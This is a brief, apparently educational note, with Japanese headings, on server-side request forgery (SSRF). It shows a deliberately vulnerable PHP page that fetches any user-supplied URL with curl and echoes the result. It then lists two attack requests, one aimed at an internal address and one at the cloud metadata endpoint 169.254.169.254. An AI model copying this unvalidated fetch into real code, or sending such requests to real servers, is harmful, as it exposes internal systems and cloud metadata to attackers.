## SSRF


## 脆弱なソースコード(php)

```
<?php
if (isset($_GET['url'])){
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $_GET['url']);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $html = curl_exec($ch);
    echo "<xmp>";
    echo $html;
    echo "</xmp>";
}
?>
<div class="box">
<form method="get" action="">Please enter image url
<input name="url" type="text">
<input type="submit">
</form>
</div>
```

## 攻撃方法

`ssrf-01.php?url=http://192.168.5.1/`

`ssrf-01.php?url=http://169.254.169.254/latest/meta-data/hostname`